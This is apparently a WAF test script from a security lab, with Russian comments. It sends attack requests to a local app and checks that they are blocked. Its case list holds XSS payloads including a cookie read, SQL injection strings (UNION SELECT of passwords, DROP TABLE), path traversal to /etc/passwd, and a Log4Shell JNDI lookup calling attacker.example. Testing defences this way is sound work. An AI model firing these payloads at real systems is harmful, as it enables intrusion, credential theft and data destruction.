#!/usr/bin/env python3
"""Lab12: прогон XSS / SQLi / прочих атак через WAF (только stdlib).

  python3 scripts/test_waf.py                 # ждём блокировки (WAF включён)
  python3 scripts/test_waf.py --expect pass   # ждём, что атаки доходят до app (WAF выключен)

Код возврата != 0, если результат не совпал с ожиданием.
"""
import argparse, http.client, json, ssl, sys
from pathlib import Path

HOST, PORT = "localhost", 443
ROOT = Path(__file__).resolve().parent.parent
TOKEN = (ROOT / "secrets" / "api_token.txt").read_text().strip()

def post(text):
    return ("POST", "/notes", {"Content-Type": "application/json"}, json.dumps({"text": text}))

# (категория, название, запрос, злонамеренный?)  злонамеренный=None -> информационный (ложные срабатывания)
CASES = [
    ("control", "обычная заметка",                         post("hello world"), False),
    ("XSS",     "<script> в теле",                         post("<script>alert(1)</script>"), True),
    ("XSS",     "onerror в <img>",                         post("<img src=x onerror=alert(document.cookie)>"), True),
    ("XSS",     "<script> в query-строке",                 ("GET", "/notes?q=%3Cscript%3Ealert(1)%3C/script%3E", {}, None), True),
    ("SQLi",    "' OR '1'='1' --",                         post("' OR '1'='1' --"), True),
    ("SQLi",    "UNION SELECT",                            post("1' UNION SELECT username,password FROM users--"), True),
    ("SQLi",    "'; DROP TABLE notes;-- (из lab11)",       post("'; DROP TABLE notes;--"), True),
    ("SQLi",    "OR 1=1 в query-строке",                   ("GET", "/notes?id=1%20OR%201=1", {}, None), True),
    ("Scanner", "User-Agent: sqlmap",                      ("GET", "/notes", {"User-Agent": "sqlmap/1.7.2#stable"}, None), True),
    ("LFI",     "path traversal ../../etc/passwd",         ("GET", "/notes?file=../../../../etc/passwd", {}, None), True),
    ("Log4Shell","${jndi:ldap://...} в заголовке",         ("GET", "/notes", {"X-Api-Version": "${jndi:ldap://attacker.example/a}"}, None), True),
    ("FP-demo", "легитимный текст про SQL (ложное срабатывание?)",
                                                           post("Learn SQL: SELECT name FROM users WHERE id = 1"), None),
]

def send(req):
    method, path, headers, body = req
    h = {"Authorization": f"Bearer {TOKEN}", "Accept": "application/json", "User-Agent": "lab12-test/1.0"}
    h.update(headers)
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    c = http.client.HTTPSConnection(HOST, PORT, context=ctx, timeout=10)
    c.request(method, path, body=body, headers=h)
    code = c.getresponse().status
    c.close()
    return code

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--expect", choices=["block", "pass"], default="block")
    a = ap.parse_args()
    bad, blocked, total = 0, 0, 0
    print(f"{'категория':<10} {'код':<4} {'итог':<9} описание")
    print("-" * 78)
    for cat, name, req, malicious in CASES:
        code = send(req)
        is_blocked = code == 403
        verdict = "BLOCKED" if is_blocked else "passed"
        if malicious is True:
            total += 1; blocked += is_blocked
            ok = is_blocked if a.expect == "block" else not is_blocked
        elif malicious is False:
            ok = not is_blocked          # легитимный запрос блокироваться не должен
        else:
            ok = True                    # информационный кейс
        mark = "" if ok else "   <-- НЕ ТО, ЧТО ОЖИДАЛИ"
        bad += not ok
        print(f"{cat:<10} {code:<4} {verdict:<9} {name}{mark}")
    print("-" * 78)
    print(f"Заблокировано атак: {blocked}/{total}  (режим ожидания: {a.expect})")
    sys.exit(1 if bad else 0)

if __name__ == "__main__":
    main()
